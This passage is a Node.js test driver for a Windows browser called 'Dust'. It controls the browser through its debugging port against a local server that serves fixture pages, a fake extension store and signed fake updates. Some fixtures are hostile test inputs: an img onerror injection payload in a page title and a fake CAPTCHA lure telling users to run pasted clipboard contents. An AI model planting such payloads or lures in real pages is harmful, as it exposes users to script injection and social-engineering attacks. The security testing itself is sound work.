// Drives the real browser through its debugging port, against a server on this computer.
// Usage: node tests/drive.mjs [--keys] [--part=1|2|3|4|5|6|7|8|9|10|11|12|13|14|15|16|17|18] (the parts do not need each other and can run at the same time)
import { spawn, execFileSync } from "node:child_process";
import { createServer } from "node:http";
import net from "node:net";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createHash, generateKeyPairSync, sign } from "node:crypto";

const withKeys = process.argv.includes("--keys"); // takes over the screen and keyboard
const exe = path.resolve(process.env.DUST_EXE ?? "target/debug/dust.exe"); // another copy, when that one is in use
// Only a debug build hides its windows and keeps away from the real Dust. A released one would show itself to whoever sits here.
for (const file of [exe]) if (!fs.readFileSync(file).includes("BROWSER_TEST_BACKGROUND")) { console.error(`${file} is a released build. The tests need a debug build.`); process.exit(2); }

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "browser-drive-"));
const sleep = ms => new Promise(r => setTimeout(r, ms));
const stamp = Date.now();
const plainRequests = [];
const pages = {
  "/": `<title>Home</title><h1>Home page</h1><p>needle one needle two needle</p>`,
  "/second": `<title>Second</title>second`,
  "/evil-title": `<title>&lt;img src=x onerror="document.title='HACKED'"&gt;</title>x`,
  "/link": `<title>Link</title><body style="margin:0"><a href="/second" style="display:block;height:100vh">link</a>`,
  "/box": `<title>Box</title><input id="box" autofocus><p style="height:3000px">needle needle`,
  "/box?tall": `<title>Tall</title><input id="box"><p style="height:3000px">tall`,
  "/box?typed": `<title>Typed</title><input id="box">`,
  "/icon": `<title>Icon</title><link rel="icon" href="/dot.png"><input id="box" value="hello world"><p>text</p>`,
  "/article": `<title>Story</title><meta name="author" content="A. Writer"><nav><p>${"Menu words that nobody wants to read here at all. ".repeat(3)}</p></nav><article><h1>The story</h1>${["First", "Second", "Third", "Fourth"].map(n => `<p>${n} part. ${"This is a sentence of the story, long enough to read. ".repeat(6)}</p>`).join("")}<h2>&lt;b&gt;Later&lt;/b&gt;</h2><blockquote>Someone said it.</blockquote><pre>let x = 1;</pre></article><footer><p>${"Footer words. ".repeat(9)}</p></footer>`,
  "/busy": `<title>Busy</title><script>window.n = 0; setInterval(() => n++, 50)</script>`,
  "/player": `<title>Player</title><audio id="a" loop src="/tone.wav"></audio><script>navigator.mediaSession.metadata = new MediaMetadata({ title: "A <b>song</b>", artist: "The band" })</script>`,
  "/login": `<title>Login</title><form action="/second"><input id="user" name="user" autocomplete="username"><input id="pass" type="password" name="pass" autocomplete="current-password"><button id="go">Go</button></form>`,
  "/join": `<title>Join</title><form action="/second"><input id="mail" type="email"><input id="one" type="password" autocomplete="new-password"><input id="two" type="password" autocomplete="new-password"></form>`,
  "/many": `<title>Many</title><p>words to find</p><a href="/second">a link</a><br><img src="/dot.png" width="60" height="60"><br><input id="box" value="text">`,
  "/news": `<title>News</title><p>text</p><div class="advert">buy</div><div id="ad_box">buy</div><script>loadedAd = false</script><img src="http://ads.test/pic.png"><script src="http://ads.test/ad.js"></script>`,
  "/film": `<title>Film</title><body style="margin:0"><video id="play" style="display:block;width:400px;height:200px;background:#222"></video><button id="button">Open</button> <a id="link" href="http://other.test/linked" target="_blank">other</a><script>w = null, next = "", then = ""; const pop = () => { w = window.open(next); if (then) setTimeout(() => { w.location = then; then = ""; }, 200); }; play.onclick = pop; button.onclick = pop;</script>`,
  "/shell": `<title>Shell</title><script>document.write('<iframe src="http://localhost:' + location.port + '/inner"></iframe>')</script>`,
  "/inner": `<title>Inner</title>inner<script src="http://ads.test/in-frame.js"></script><script src="/fine.js"></script>`,
  "/robot": `<title>Robot</title><p>Press the Windows key + R, then Ctrl + V and Enter</p><button style="position:fixed;left:20px;top:60px;width:120px;height:40px">I am human</button>`,
  "/tube": `<title>Tube</title><script>var ytInitialPlayerResponse = { adSlots: [1], newAds: [1], videoDetails: { title: "film" } }; got = JSON.parse('{"playerResponse":{"adPlacements":[1],"keep":1},"newAds":[1],"entries":[{"command":{"reelWatchEndpoint":{"adClientParams":{"isAd":true}}}},{"n":1}]}')</script><div class="ad-showing" id="player"><video id="film" src="/ad.wav" muted></video></div>`,
  "/says": `<title>Says</title><button id="a">x</button>`,
  "/popup": `<title>Popup</title><script>window.open("/second")</script>`,
};
// Twenty seconds of a very quiet tone.
const tone = (n => { const b = Buffer.alloc(44 + n * 2); b.write("RIFF", 0); b.writeUInt32LE(36 + n * 2, 4); b.write("WAVEfmt ", 8); b.writeUInt32LE(16, 16); b.writeUInt16LE(1, 20); b.writeUInt16LE(1, 22); b.writeUInt32LE(8000, 24); b.writeUInt32LE(16000, 28); b.writeUInt16LE(2, 32); b.writeUInt16LE(16, 34); b.write("data", 36); b.writeUInt32LE(n * 2, 40); for (let i = 0; i < n; i++) b.writeInt16LE(Math.round(40 * Math.sin(i / 4)), 44 + i * 2); return b; })(160000);
// A store on this computer, whose files are signed like those of Chrome's store.
const crxFiles = new Map(), storeRequests = [];
function makeCrx(files, { spoil = false } = {}) {
  const { publicKey, privateKey } = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const key = publicKey.export({ type: "spki", format: "der" }), hash = createHash("sha256").update(key).digest().subarray(0, 16);
  const id = [...hash].flatMap(b => [b >> 4, b & 15]).map(n => String.fromCharCode(97 + n)).join("");
  const own = fs.mkdtempSync(path.join(dir, "crx-")), zip = own + ".zip";
  for (const [name, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(own, name)), { recursive: true }); fs.writeFileSync(path.join(own, name), text); }
  execFileSync("C:/Windows/System32/tar.exe", ["-a", "-cf", zip, "-C", own, ...new Set(Object.keys(files).map(n => n.split("/")[0]))]);
  const field = (n, data) => { const out = []; for (let v of [n * 8 + 2, data.length]) { while (v >= 128) { out.push(v % 128 + 128); v = Math.floor(v / 128); } out.push(v); } return Buffer.concat([Buffer.from(out), data]); };
  const size = n => { const b = Buffer.alloc(4); b.writeUInt32LE(n); return b; };
  const archive = fs.readFileSync(zip), about = field(1, hash);
  const signature = sign("sha256", Buffer.concat([Buffer.from("CRX3 SignedData\0"), size(about.length), about, archive]), privateKey);
  const header = Buffer.concat([field(2, Buffer.concat([field(1, key), field(2, signature)])), field(10000, about)]);
  if (spoil) archive[archive.length - 1] ^= 1;
  return { id, file: Buffer.concat([Buffer.from("Cr24"), size(3), size(header.length), header, archive]) };
}
// Lists against advertisements, and what was asked for although they name it.
const seenHosts = [];
// Releases of Dust as GitHub lists them, signed with a key made for this run.
let releases = [], releaseFiles = {}, releaseAsks = 0;
const maker = generateKeyPairSync("ec", { namedCurve: "P-256" }), makerKey = (j => Buffer.concat([Buffer.from(j.x, "base64url"), Buffer.from(j.y, "base64url")]).toString("base64"))(maker.publicKey.export({ format: "jwk" }));
function publish(version, notes, { key = maker.privateKey, says = version, spoil = false, program = Buffer.from(`installer of ${version}`) } = {}) {
  const about = Buffer.from(JSON.stringify({ version: says, notes, files: [{ arch: "x64", name: "DustSetup-x64.exe", size: program.length, sha256: createHash("sha256").update(program).digest("hex") }] }));
  const files = { "dust-update.json": about, "dust-update.sig": sign("sha256", about, { key, dsaEncoding: "ieee-p1363" }).toString("base64"), "DustSetup-x64.exe": spoil ? Buffer.from(program).fill(120, 0, 3) : program };
  for (const [name, file] of Object.entries(files)) releaseFiles[`${version}/${name}`] = file;
  releases.unshift({ tag_name: `v${version}`, draft: false, assets: Object.keys(files).map(name => ({ name, browser_download_url: `https://github.example/release/${version}/${name}` })) });
}
const lists = { "/list/easylist/easyprivacy.txt": "||follow.test^", "/list/easylist/easylist.txt": "||ads.test^\n||pop.test^$popup\n##.advert\n###ad_box\nwww.youtube.com##+js(json-prune, newAds)\nwww.youtube.com##+js(set, ytInitialPlayerResponse.newAds, undefined)", "/list/StevenBlack/hosts/master/alternates/gambling-only/hosts": "0.0.0.0 lucky.test" };
const adRequests = [], leakRequests = [];
// The search engine's ideas for what is being typed. Some words are answered late.
const guessed = [];
const server = createServer((req, res) => {
  if (req.url.startsWith("/complete?q=")) {
    const words = decodeURIComponent(req.url.slice(12));
    guessed.push({ words, cookie: req.headers.cookie });
    res.writeHead(200, { "Content-Type": "application/json" });
    return void setTimeout(() => res.end(JSON.stringify([words, [words, `${words} one`, `<b>${words}</b> two`, `${words} three`]])), words === "slow" ? 1500 : 0);
  }
  if (req.url.startsWith("/service/update2/crx")) {
    storeRequests.push(req.url);
    const file = crxFiles.get(/id%3D([a-p]{32})/.exec(req.url)?.[1]);
    res.writeHead(file ? 200 : 404);
    return res.end(file);
  }
  if (req.url.startsWith("/detail/")) { res.writeHead(200, { "Content-Type": "text/html" }); return res.end("<title>In the store</title><button style='position:fixed;left:40px;top:40px'>Add to Chrome</button>"); }
  if (!req.headers.host.startsWith("127.")) plainRequests.push(req.headers.host + req.url);
  if (req.url === "/worker.js") { res.writeHead(200, { "Content-Type": "text/javascript" }); return res.end("self.addEventListener('install', () => self.skipWaiting()); self.addEventListener('activate', e => e.waitUntil(clients.claim()));"); }
  if (req.url.startsWith("/file/")) {
    res.writeHead(200, { "Content-Type": "application/octet-stream", "Content-Disposition": `attachment; filename="${req.url.slice(6)}"` });
    return res.end("harmless text");
  }
  if (req.url.startsWith("/range/")) { leakRequests.push({ url: req.url, padding: req.headers["add-padding"] }); return res.end("0018A45C4D1DEF81644B54AB7F969B88D65:10\r\n1E4C9B93F3F0682250B6CF8331B7EE68FD8:99\r\n2DC183F740EE76F27B78EB39C8AD972A757:0"); }
  seenHosts.push(req.headers.host ?? "");
  if (req.url.startsWith("/repos/")) { releaseAsks++; res.writeHead(200, { "Content-Type": "application/json" }); return res.end(JSON.stringify(releases)); }
  if (req.url.startsWith("/release/")) { const file = releaseFiles[decodeURIComponent(req.url.slice(9))]; res.writeHead(file ? 200 : 404); return res.end(file); }
  if (req.url.startsWith("/list/")) { res.writeHead(lists[req.url] ? 200 : 404); return res.end(lists[req.url]); }
  if (req.headers.host.startsWith("ads.")) adRequests.push(req.url);
  if (req.url === "/dot.png") { res.writeHead(200, { "Content-Type": "image/png" }); return res.end(Buffer.from("iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAIAAACQkWg2AAAAFklEQVR4nGM4YSNCEmIY1TCqYfhqAACQMxgQN89sbgAAAABJRU5ErkJggg==", "base64")); }
  if (req.url === "/tone.wav") { res.writeHead(200, { "Content-Type": "audio/wav", "Accept-Ranges": "none" }); return res.end(tone); }
  if (req.url === "/fine.js") { res.writeHead(200, { "Content-Type": "text/javascript" }); return res.end("window.fine = 1"); }
  if (req.url === "/ad.wav") { const from = Number(/bytes=(\d+)/.exec(req.headers.range ?? "")?.[1] ?? 0); res.writeHead(206, { "Content-Type": "audio/wav", "Accept-Ranges": "bytes", "Content-Range": `bytes ${from}-${tone.length - 1}/${tone.length}`, "Content-Length": tone.length - from }); return res.end(tone.subarray(from)); }
  if (req.url === "/broken") return req.socket.destroy();
  if (req.url === "/empty-500") { res.writeHead(500); return res.end(); }
  if (req.url === "/own-404") { res.writeHead(404, { "Content-Type": "text/html" }); return res.end("<title>Own 404</title>the site's own words"); }
  if (req.url === "/member") { const who = req.headers.authorization; res.writeHead(who ? 200 : 401, { "Content-Type": "text/html", "WWW-Authenticate": 'Basic realm="x"' }); return res.end(`<title>${who ? "Member" : "Nobody"}</title>${who ?? ""}`); }
  if (req.url === "/204") { res.writeHead(204); return res.end(); }
  if (req.url === "/to-insecure") { res.writeHead(302, { Location: "http://redirected.test/page" }); return res.end(); }
  if (req.url === "/slow-file") {
    res.writeHead(200, { "Content-Type": "application/octet-stream", "Content-Length": 1e6, "Content-Disposition": `attachment; filename="slow-${stamp}.bin"` });
    return res.write("x".repeat(1000));
  }
  res.writeHead(200, { "Content-Type": "text/html" });
  res.end(pages[req.url] ?? "<title>Other</title>other");
});
const silent = net.createServer(s => s.on("error", () => {})); // accepts, never answers
const listen = s => new Promise(r => s.listen(0, "127.0.0.1", () => r(s.address().port)));
const port = await listen(server), silentPort = await listen(silent);
const base = `http://127.0.0.1:${port}`;

const wantedPart = Number(process.argv.find(a => a.startsWith("--part="))?.slice(7) ?? 0);
let debugPort, child;
async function launch(...more) {
  debugPort = 9400 + 100 * (wantedPart || 0) + Math.floor(Math.random() * 50); // parts run at the same time
  child = spawn(exe, ["--data-dir", dir, ...more], { env: { ...process.env, ...(withKeys ? {} : { BROWSER_TEST_BACKGROUND: "1", BROWSER_TEST_STORE: base, BROWSER_TEST_UPDATE_KEY: makerKey, BROWSER_TEST_HOME: path.join(dir, "home"), BROWSER_TEST_MOUSE: path.join(dir, "mouse"), BROWSER_TEST_LEFT: String(5000 + 3000 * wantedPart), BROWSER_TEST_SLEEP_MS: process.env.BROWSER_TEST_SLEEP_MS ?? "3600000" }), BROWSER_TEST_ARGUMENTS:
    `--remote-debugging-port=${debugPort} --host-resolver-rules="MAP silent.test:443 127.0.0.1:${silentPort},MAP www.google.com:443 127.0.0.1:${port},MAP *.test 127.0.0.1:${port}"` } });
  const mine = child;
  mine.stderr.on("data", d => console.log(`      browser: ${d}`));
  mine.on("exit", code => { if (!mine.stopping) console.log(`      BROWSER EXITED with code ${code}`); });
  await until("window ready", async () => (await uis()).length === 1 && await run(await ui(), "!!state && state.type === \"state\""), 15000);
  await until("menus ready", async () => run(await popup(), "document.readyState === 'complete' && typeof shows === 'object'"), 15000);
}
const targets = async () => { try { return (await (await fetch(`http://127.0.0.1:${debugPort}/json`, { signal: AbortSignal.timeout(3000) })).json()).filter(t => t.type === "page"); } catch { return []; } };
const everything = async () => { try { return await (await fetch(`http://127.0.0.1:${debugPort}/json`, { signal: AbortSignal.timeout(3000) })).json(); } catch { return []; } };
const uis = async () => (await targets()).filter(t => t.url === "https://browser-ui.invalid/");
const popup = async () => (await targets()).find(t => t.url === "https://browser-ui.invalid/menu"); // menus, suggestions and questions
const popupText = async () => run(await popup(), `document.getElementById("root").innerText`);
const popupOpen = async (part = "") => until(`popup with "${part}"`, async () => { const t = await popupText(); return t && t.includes(part) && t; });
const popupGone = async () => until("popup closed", async () => !(await popupText()));
const popupKey = async (key, code = 0) => { for (const type of ["keyDown", "keyUp"]) await cdp(await popup(), "Input.dispatchKeyEvent", { type, key, windowsVirtualKeyCode: code }); };
const pick = async label => run(await popup(), `[...document.querySelectorAll("#root button")].find(b => (b.querySelector("span:not(.icon):not(.pic)") ?? b).textContent === ${JSON.stringify(label)}).click()`);
const more = async (label, part = "") => { await run(await popup(), `[...document.querySelectorAll(".main [aria-haspopup]")].find(b => b.textContent.includes(${JSON.stringify(label)})).click()`); return until(`list of "${label}"`, async () => { const t = await run(await popup(), `document.querySelector(".fly")?.innerText`); return t && t.includes(part) && t; }); };
const inMenu = async expression => run(await popup(), expression);
const way = async label => inMenu(`[...document.querySelectorAll(".way")].find(b => b.textContent.includes(${JSON.stringify(label)})).click()`); // a line that leads on
// The number of cookies comes a moment later and draws the menu again, so wait for it too.
const siteMenu = async (part = "Tracking prevention") => { await run(await ui(), `$("security").click()`); await until("cookies counted", async () => /(No|\d+) cookies?/.test(await popupText())); return popupOpen(part); };
// Focus mode starts from its card.
async function focusOn({ goal = "", minutes = 25, stay = false, hush = false } = {}) {
  await send("shortcut", { name: "focus_mode" }); await popupOpen("Focus on this tab");
  await inMenu(`{ const [goal, own] = document.querySelectorAll(".focuscard .box"); goal.value = ${JSON.stringify(goal)}; if (${minutes}) { own.value = ${minutes}; own.dispatchEvent(new Event("input")); } else [...document.querySelectorAll(".times button")].at(-1).click(); [${stay}, ${hush}].forEach((on, i) => { const f = document.querySelectorAll(".flip")[i]; if ((f.ariaChecked === "true") !== on) f.click(); }); document.querySelector(".focuscard .primary").click(); }`);
  await until("focus mode", async () => (await state()).focus);
}
const type = async (selector, text) => run(await ui(), `(b => { b.focus(); b.value = ${JSON.stringify(text)}; b.dispatchEvent(new InputEvent("input", { bubbles: true })); })(document.querySelector(${JSON.stringify(selector)}))`);
const uiKey = async (selector, key) => run(await ui(), `document.querySelector(${JSON.stringify(selector)}).dispatchEvent(new KeyboardEvent("keydown", { key: ${JSON.stringify(key)}, bubbles: true, cancelable: true }))`);
const sockets = new Map();
let nextId = 1;
async function cdp(target, method, params = {}) {
  let s = sockets.get(target.id);
  if (!s) {
    const ws = new WebSocket(target.webSocketDebuggerUrl);
    s = { ws, waiting: new Map() };
    ws.onmessage = m => { const d = JSON.parse(m.data); s.waiting.get(d.id)?.(d); s.waiting.delete(d.id); };
    ws.onclose = () => { sockets.delete(target.id); s.waiting.forEach(f => f({ error: "closed" })); };
    await new Promise((ok, no) => { ws.onopen = ok; ws.onerror = () => no(new Error("no connection to the page")); setTimeout(() => no(new Error("the page did not answer")), 5000); });
    sockets.set(target.id, s);
  }
  const id = nextId++;
  return new Promise(r => { s.waiting.set(id, r); setTimeout(() => r({ error: "timeout" }), 5000); s.ws.send(JSON.stringify({ id, method, params })); });
}
async function run(target, expression, options = {}) {
  const r = await cdp(target, "Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true, ...options });
  if (r.error || r.result.exceptionDetails) throw new Error(JSON.stringify(r.error ?? r.result.exceptionDetails.exception?.description));
  return r.result.result.value;
}
// Pictures to look at, only when a folder is given for them.
const shot = async (name, target) => { if (!process.env.DUST_SHOTS) return; await sleep(400); const r = await cdp(target ?? await ui(), "Page.captureScreenshot", { format: "png" }); fs.writeFileSync(path.join(process.env.DUST_SHOTS, name + ".png"), Buffer.from(r.result.data, "base64")); };
const shotPopup = async name => shot(name, await popup());
let front = 0; // which window
const ui = async () => (await uis())[front];
const state = async () => run(await ui(), "state");
const send = async (cmd, data = {}) => run(await ui(), `send(${JSON.stringify(cmd)}, ${JSON.stringify(data)})`);
const click = async selector => { await sleep(650); return run(await ui(), `document.querySelector(${JSON.stringify(selector)}).click()`); };
const clickText = async text => { await sleep(650); return run(await ui(), `[...document.querySelectorAll("button")].find(b => b.textContent === ${JSON.stringify(text)}).click()`); };
const site = async part => (await targets()).find(t => t.url.includes(part) && !t.url.startsWith("https://browser-ui"));
async function until(what, check, ms = 8000) {
  const end = Date.now() + ms;
  let last;
  while (Date.now() < end) {
    try { last = await check(); if (last) return last; } catch (e) { last = e.message; }
    await sleep(80);
  }
  throw new Error(`timed out waiting for: ${what} (last: ${JSON.stringify(last)})`);
}
const go = async (text, title) => { await send("go", { text }); if (title) await until(`page "${title}"`, async () => { const s = await state(); return !s.loading && s.view === "web" && s.tabs.find(t => t.id === s.active).title === title; }); };
const same = (a, b, what) => { if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what}: got ${JSON.stringify(a)}, expected ${JSON.stringify(b)}`); };

// Real keys, through one helper that refuses to type when the test window is not in front.
let typist, reply;
const ask = line => new Promise((ok, no) => {
  if (!typist) {
    typist = spawn("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "keys.ps1"), "-ProcessId", child.pid]);
    let text = "";
    typist.stdout.on("data", d => { text += d; const at = text.indexOf("\n"); if (at >= 0) { reply(text.slice(0, at).trim()); text = text.slice(at + 1); } });
  }
  const late = setTimeout(() => no(new Error("the key helper did not answer")), 10000);
  reply = answer => { clearTimeout(late); ok(answer); };
  typist.stdin.write(line + "\n");
});
const keys = async text => { const got = await ask("keys " + text); if (got !== "sent") throw new Error("the browser window was " + got); await sleep(120); };

let failed = 0, part = 1;
const only = process.argv.find(a => a.startsWith("--only="))?.slice(7);
async function test(name, body) {
  if ((only && !new RegExp(only).test(name)) || (wantedPart && wantedPart !== part)) return;
  const at = Date.now();
  try { await body(); console.log(`ok    ${name} (${Date.now() - at} ms)`); }
  catch (e) { failed++; console.log(`FAIL  ${name}\n      ${e.message}`); }
}
const stop = async () => { child.stopping = true; 
  const mine = child, over = mine.exitCode !== null || mine.signalCode !== null ? Promise.resolve() : new Promise(r => mine.once("exit", r));
  try { execFileSync("taskkill", ["/PID", mine.pid, "/T", "/F"], { stdio: "ignore" }); } catch {}
  sockets.clear(); await Promise.race([over, sleep(10000)]); await released();
};
// The engine holds this file as long as it runs. A new Dust must not start before the old engine has gone.
const released = async () => { for (let i = 0; i < 100; i++) { const held = fs.globSync("**/EBWebView/lockfile", { cwd: dir, exclude: f => ["Browsing", "Interface", "Private", "Default"].includes(f.name ?? f) }); if (!held.length) break; await sleep(100); } await sleep(300); };
const downloads = path.join(os.homedir(), "Downloads");

await launch();
try {
if (withKeys) {
  const view = async name => until(name, async () => (await state()).view === name);
  const count = async n => until(n + " tabs", async () => (await state()).tabs.length === n);
  const at = async i => until("tab " + i, async () => { const s = await state(); return s.tabs.findIndex(t => t.id === s.active) === i; });
  const inAddress = async () => until("cursor in the address bar", async () => run(await ui(), 'document.hasFocus() && document.activeElement.id === "address"'));
  const page = async part => (await targets()).find(t => t.url === base + part);
  const inPage = async part => until("keyboard in the page", async () => run(await page(part), "document.hasFocus()"));
  const raise = async () => { for (let i = 0; i < 6; i++) { if (await ask("raise") === "sent") return; await sleep(700); } throw new Error("the test window could not come to the front"); };
  const key = async (name, body) => test(name, async () => { await raise(); await body(); });
  const zoom = async () => run(await page("/box"), "devicePixelRatio");
  await go(base + "/box", "Box"); // before the window has ever been in front
  await test("a page has the keyboard when its window first comes to the front", async () => { await ask("minimize"); await raise(); await inPage("/box"); });
  await key("Ctrl+T, then typing at once goes into an empty address bar", async () => {
    await go(base + "/box", "Box"); await keys("^t"); await count(2); await inAddress();
    await keys("abc"); same(await run(await ui(), '$("address").value'), "abc", "address bar");
  });
  await key("Ctrl+W, Ctrl+Shift+T, Ctrl+F4", async () => {
    await keys("^w"); await count(1); await go(base + "/box", "Box"); await keys("^t"); await count(2);
    await go(base + "/second", "Second"); await keys("^{F4}"); await count(1); await keys("^+t"); await count(2);
    await until("reopened", async () => (await state()).tabs[1].title === "Second");
  });
  await key("Ctrl+Tab, Ctrl+Shift+Tab, Ctrl+PageUp/Down, Ctrl+1, Ctrl+9", async () => {
    await keys("^t"); await count(3); await at(2);
    for (const [k, i] of [["^{TAB}", 0], ["^+{TAB}", 2], ["^{PGUP}", 1], ["^{PGDN}", 2], ["^1", 0], ["^9", 2], ["^2", 1]]) { await keys(k); await at(i); }
  });
  await key("Ctrl+Shift+PageUp/Down move the tab", async () => { await keys("^+{PGUP}"); await at(0); await keys("^+{PGDN}"); await at(1); await keys("^9"); await keys("^w"); await count(2); await keys("^1"); await at(0); });
  await key("Ctrl+L, Alt+D and F6 go to the address bar, and Esc goes back to the page", async () => {
    for (const k of ["^l", "%d", "{F6}"]) { await keys(k); await inAddress(); await keys("{ESC}"); await inPage("/box"); }
  });
  await key("Ctrl+A, C, X, V, Z and Y work in a page", async () => {
    const t = await page("/box");
    await run(t, 'window.seen = []; box = document.querySelector("#box"); box.value = ""; box.focus(); for (const n of ["copy", "cut", "paste"]) box.addEventListener(n, e => { seen.push(n); if (n === "paste") e.preventDefault(); }); 0');
    await keys("hello"); await keys("^a"); same(await run(t, "box.selectionEnd - box.selectionStart"), 5, "selected");
    await keys("{END}"); await keys("^c"); await keys("^x"); await keys("^v"); same(await run(t, "seen"), ["copy", "cut", "paste"], "events");
    await keys("^z"); same(await run(t, "box.value.length < 5"), true, "undone"); await keys("^y"); same(await run(t, "box.value"), "hello", "redone");
  });
  await key("Ctrl+F, Enter, F3 and Esc", async () => {
    await keys("^f"); await until("find box", async () => run(await ui(), 'document.hasFocus() && document.activeElement.id === "find-text"'));
    await keys("needle"); await until("matches", async () => (await state()).find?.count === 2);
    const a = (await state()).find.index; await keys("{ENTER}"); await until("next", async () => (await state()).find.index !== a);
    await keys("{F3}"); await until("next again", async () => (await state()).find.index === a);
    await keys("{ESC}"); await until("closed", async () => !(await state()).find); await inPage("/box");
  });
  await key("Ctrl+Plus, Ctrl+Minus and Ctrl+0", async () => {
    const a = await zoom(); await keys("^{+}"); await until("bigger", async () => await zoom() > a);
    await keys("^0"); await until("normal", async () => await zoom() === a); await keys("^-"); await until("smaller", async () => await zoom() < a); await keys("^0");
  });
  await key("Ctrl+R, F5, Ctrl+Shift+R and Ctrl+F5 reload", async () => {
    for (const k of ["^r", "{F5}", "^+r", "^{F5}"]) { await run(await page("/box"), "window.mark = 1"); await keys(k); await until(k, async () => run(await page("/box"), "window.mark === undefined && document.readyState === 'complete'")); }
  });
  await key("Alt+Left, Alt+Right and Alt+Home", async () => {
    await go(base + "/second", "Second"); await keys("%{LEFT}"); await until("back", async () => (await state()).address.endsWith("/box"));
    await keys("%{RIGHT}"); await until("forward", async () => (await state()).address.endsWith("/second"));
    await keys("%{HOME}"); await view("start"); await inAddress(); await keys("^k"); await inAddress(); await keys("%{LEFT}"); await view("web");
  });
  await key("Ctrl+H, Ctrl+J, Ctrl+Shift+O, Ctrl+Comma and F1", async () => {
    for (const [k, v] of [["^h", "history"], ["^j", "downloads"], ["^+o", "favorites"], ["^,", "settings"], ["{F1}", "shortcuts"]]) { await keys(k); await view(v); }
    await keys("%{LEFT}"); await view("web");
  });
  await key("Ctrl+D adds and removes a favorite", async () => { await keys("^d"); await until("added", async () => (await state()).favorite); await keys("^d"); await until("removed", async () => !(await state()).favorite); });
  await key("F11 turns full screen on and off", async () => { await keys("{F11}"); await until("on", async () => (await state()).fullscreen); await keys("{F11}"); await until("off", async () => !(await state()).fullscreen); });
  await key("Ctrl+Enter and Alt+Enter in the address bar", async () => {
    const n = (await state()).tabs.length; await keys("^l"); await inAddress(); await keys(base.replace("http://", "") + "/second"); await keys("%{ENTER}"); await count(n + 1); await keys("^w"); await count(n);
    await run(await ui(), "window.sent = []; const real = chrome.webview.postMessage.bind(chrome.webview); chrome.webview.postMessage = m => { sent.push(m.text); if (m.cmd !== 'go') real(m); }; window.undo = () => { chrome.webview.postMessage = real; }; 0");
    await keys("^l"); await inAddress(); await keys("example"); await keys("^{ENTER}");
    const sent = await run(await ui(), "undo(); sent"); same(sent.includes("www.example.com"), true, "www.example.com");
  });
  await key("Ctrl+click opens a tab in the background", async () => {
    await go(base + "/link", "Link"); const s = await state(); same(await ask("click"), "sent", "click");
    await count(s.tabs.length + 1); await sleep(400); same((await state()).active, s.active, "front tab"); await until("loaded behind", async () => (await state()).tabs.some(t => t.title === "Second" && t.id !== s.active));
  });
  await key("Ctrl+Shift+Delete opens the choices and deletes nothing", async () => { await keys("^+{DEL}"); await view("settings"); await until("choices", async () => run(await ui(), `!!$("clear-go")`)); await send("close_view"); });
  const inPopup = async () => until("keyboard in the popup", async () => await ask("front") === "BrowserPopup" && run(await popup(), "document.hasFocus()"));
  const front = async () => until("window in front", async () => await ask("front") === "BrowserWindow");
  await key("Alt+F opens the menu, arrows and letters move in it, Esc goes back to the page", async () => {
    await go(base + "/box", "Box"); await keys("%f"); await popupOpen("New tab"); await inPopup();
    await keys("{DOWN}"); same(await run(await popup(), "document.activeElement.innerText.includes('New tab')"), true, "first");
    await keys("{ESC}"); await popupGone(); await front(); await inPage("/box");
    await keys("{F10}"); await popupOpen("New tab"); await inPopup(); await keys("h"); await keys("{ENTER}"); await keys("{ENTER}"); await popupGone(); await view("history"); await front();
    await keys("%{LEFT}"); await view("web"); await inPage("/box");
  });
  await key("Find and Search tabs in the menu get the keyboard", async () => {
    await keys("%f"); await inPopup(); await keys("e"); await keys("e"); await keys("{ENTER}"); await keys("{ENTER}"); await popupGone();
    await until("find box", async () => run(await ui(), 'document.hasFocus() && document.activeElement.id === "find-text"')); await sleep(400);
    same(await run(await ui(), "document.activeElement.id"), "find-text", "still there"); await keys("{ESC}"); await inPage("/box");
    const s = await state(); await keys("^t"); await count(s.tabs.length + 1); await inAddress();
    await keys("%f"); await inPopup(); await keys("m"); await keys("m"); await keys("{ENTER}"); await keys("s"); await keys("{ENTER}"); await popupOpen("This tab"); await inPopup(); await sleep(400);
    await keys("box"); await keys("{ENTER}"); await popupGone(); await front(); await until("switched", async () => (await state()).active === s.active); await inPage("/box");
    await send("close_tab", { id: (await state()).tabs.find(t => !s.tabs.some(o => o.id === t.id)).id }); await count(s.tabs.length);
  });
  await key("suggestions leave the keyboard in the address bar, and Down and Enter open one", async () => {
    await go(base + "/box", "Box"); await keys("^l"); await inAddress(); await keys("secon"); await popupOpen("Second"); await inAddress();
    same(await ask("front"), "BrowserWindow", "front"); await until("fills", async () => run(await ui(), "offered.fills.length > 1"));
    await keys("{DOWN}"); await keys("{ENTER}"); await popupGone(); await until("opened", async () => (await state()).address.includes("/second")); await go(base + "/box", "Box");
  });
  await key("copy, cut and paste work from the right-click menu", async () => {
    const t = await page("/box"); await keys("^l"); await inAddress(); await keys("{ESC}"); await inPage("/box");
    await run(t, 'window.seen = []; box = document.querySelector("#box"); box.value = "hello"; box.focus(); for (const n of ["copy", "cut", "paste"]) box.addEventListener(n, e => { seen.push(n); e.preventDefault(); }); 0');
    const [x, y] = await run(t, "(r => [r.left + 20, r.top + r.height / 2])(box.getBoundingClientRect())");
    for (const name of ["Copy", "Cut", "Paste"]) {
      await run(t, "box.select()");
      for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x, y, button: "right", clickCount: 1 });
      await popupOpen("Paste as plain text"); await inPopup(); await run(await popup(), `[...document.querySelectorAll(".round")].find(b => b.ariaLabel === "${name}").click()`); await popupGone(); await inPage("/box");
    }
    await until("events", async () => (await run(t, "seen.length")) === 3); same(await run(t, "seen"), ["copy", "cut", "paste"], "events");
  });
  await key("a menu closes when the window does not have the keyboard any more", async () => { await keys("%f"); await inPopup(); await ask("minimize"); await popupGone(); });
  await key("Ctrl+N and Ctrl+Shift+N open windows, Ctrl+Shift+W closes them", async () => {
    for (const k of ["^n", "^+n"]) { await keys(k); await until("window", async () => (await uis()).length === 2 && (await Promise.all((await uis()).map(u => run(u, "!!state")))).every(Boolean)); await sleep(700); await keys("^+w"); await until("closed", async () => (await uis()).length === 1); await sleep(300); }
  });
